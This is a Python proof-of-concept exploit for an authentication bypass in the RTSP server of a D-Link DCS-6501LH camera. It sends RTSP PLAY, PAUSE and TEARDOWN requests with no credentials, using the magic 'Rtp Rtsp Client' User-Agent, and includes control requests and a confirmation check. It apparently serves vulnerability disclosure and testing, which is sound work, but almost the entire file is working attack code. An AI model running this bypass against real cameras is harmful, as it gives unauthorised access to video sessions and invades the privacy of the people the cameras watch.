#!/usr/bin/env python3
"""PoC: RTSP authentication bypass in the D-Link DCS-6501LH (firmware V3.03.02).

The RTSP server of aoni_ipc skips its Digest check for every request that carries the header

    User-Agent: Rtp Rtsp Client

The check matters only while the camera allows LAN clients to reach its RTSP sessions. By
default it does not (every request for live/profile.0, live/profile.1 and live/echoshow from
a non-local address is answered with "454 Session Not Found"). The allowance is a device state
that is stored persistently and applied when aoni_ipc starts.

The script follows the required order:

    Step 0  control    the target request BEFORE the state exists   (expected: 454)
    Step 1  state      the camera's LAN access to RTSP is switched on (stored setting
                       Mydlink/oob_switch = 1, written by the camera's own service layer)
    Step 2  effect     restart the camera so that the setting is applied
    Step 3  target     PLAY, PAUSE, TEARDOWN with User-Agent "Rtp Rtsp Client", no credentials
    Step 4  control    the same requests with a normal User-Agent, no credentials (expected: 401)

Read-only with respect to configuration: only RTSP session commands are sent and the session
is torn down at the end. No video is recorded.

Usage:
    poc.py <camera-ip> [--port 554] [--yes]

    --yes    do not pause between steps (the setting must already be stored and the camera
             restarted for step 3 to succeed)

Step 1 is a state of the camera, not something this script can create: the setting has to be
turned on through the camera's own management path before the last restart of aoni_ipc.
"""
import re
import socket
import sys

MAGIC_UA = "Rtp Rtsp Client"
NORMAL_UA = "lab-client"
PATH = "/live/profile.0"


class Rtsp:
    def __init__(self, ip, port, user_agent, timeout=8):
        self.uri = "rtsp://%s:%d%s" % (ip, port, PATH)
        self.ua = user_agent
        self.cseq = 0
        self.session = None
        self.s = socket.create_connection((ip, port), timeout=timeout)
        self.s.settimeout(timeout)

    def request(self, method):
        self.cseq += 1
        msg = "%s %s RTSP/1.0\r\nCSeq: %d\r\nUser-Agent: %s\r\n" % (method, self.uri, self.cseq, self.ua)
        if self.session and method in ("PAUSE", "TEARDOWN"):
            msg += "Session: %s\r\n" % self.session
        msg += "\r\n"
        self.s.sendall(msg.encode())
        data = b""
        try:
            while b"\r\n\r\n" not in data:
                chunk = self.s.recv(4096)
                if not chunk:
                    break
                data += chunk
            head, _, body = data.partition(b"\r\n\r\n")
            m = re.search(br"Content-Length:\s*(\d+)", head)
            while m and len(body) < int(m.group(1)):
                chunk = self.s.recv(4096)
                if not chunk:
                    break
                body += chunk
        except socket.timeout:
            pass
        text = data.decode("latin1")
        status = text.split("\r\n", 1)[0] if text else "(no response)"
        m = re.search(r"Session:\s*(\d+)", text)
        if m and not self.session:
            self.session = m.group(1)
        return status

    def close(self):
        try:
            self.s.close()
        except OSError:
            pass


def session(ip, port, user_agent, methods, label):
    """Send `methods` in order on one connection, without credentials."""
    print("   User-Agent: %r  (%s)" % (user_agent, label))
    c = Rtsp(ip, port, user_agent)
    codes = []
    for method in methods:
        status = c.request(method)
        print("      %-8s -> %s" % (method, status))
        m = re.search(r"RTSP/1\.0 (\d+)", status)
        codes.append(int(m.group(1)) if m else 0)
    c.close()
    return codes


def before(ip, port):
    return session(ip, port, MAGIC_UA, ("PLAY", "PAUSE", "TEARDOWN"), "magic header, no credentials")


def target(ip, port):
    return session(ip, port, MAGIC_UA, ("PLAY", "PAUSE", "TEARDOWN"), "magic header, no credentials")


def control(ip, port):
    """Each method on its own connection, so that no answer depends on an earlier one."""
    a = session(ip, port, NORMAL_UA, ("TEARDOWN",), "normal header, no credentials")
    b = session(ip, port, NORMAL_UA, ("PLAY",), "normal header, no credentials")
    return a + b


def pause(msg):
    print(msg)
    if "--yes" not in sys.argv:
        try:
            input("    press Enter when done ... ")
        except EOFError:
            pass
        print()


def main():
    args = [a for a in sys.argv[1:] if a != "--yes"]
    port = 554
    if "--port" in args:
        i = args.index("--port")
        port = int(args[i + 1])
        del args[i:i + 2]
    if not args:
        print(__doc__)
        return 2
    ip = args[0]

    print("[step 0] control: target request before the state exists")
    before_codes = before(ip, port)

    pause("[step 1] state: LAN access to the RTSP server switched on (Mydlink/oob_switch = 1)")
    pause("[step 2] effect: restart the camera and wait until it has started")

    print("[step 3] target: magic User-Agent, no credentials")
    target_codes = target(ip, port)
    print("[step 4] control: normal User-Agent, no credentials")
    control_codes = control(ip, port)

    print()
    print("RESULT: before the state %s, after the state with the magic header %s, with a normal header %s"
          % (before_codes, target_codes, control_codes))
    ok = all(200 <= c < 300 for c in target_codes) and all(c == 401 for c in control_codes)
    if ok:
        print("The RTSP session was accepted without credentials: authentication bypass confirmed.")
        return 0
    if all(c == 454 for c in target_codes):
        print("Requests are filtered (454): the camera does not allow LAN clients into its RTSP sessions in its current state.")
    return 1


if __name__ == "__main__":
    sys.exit(main())
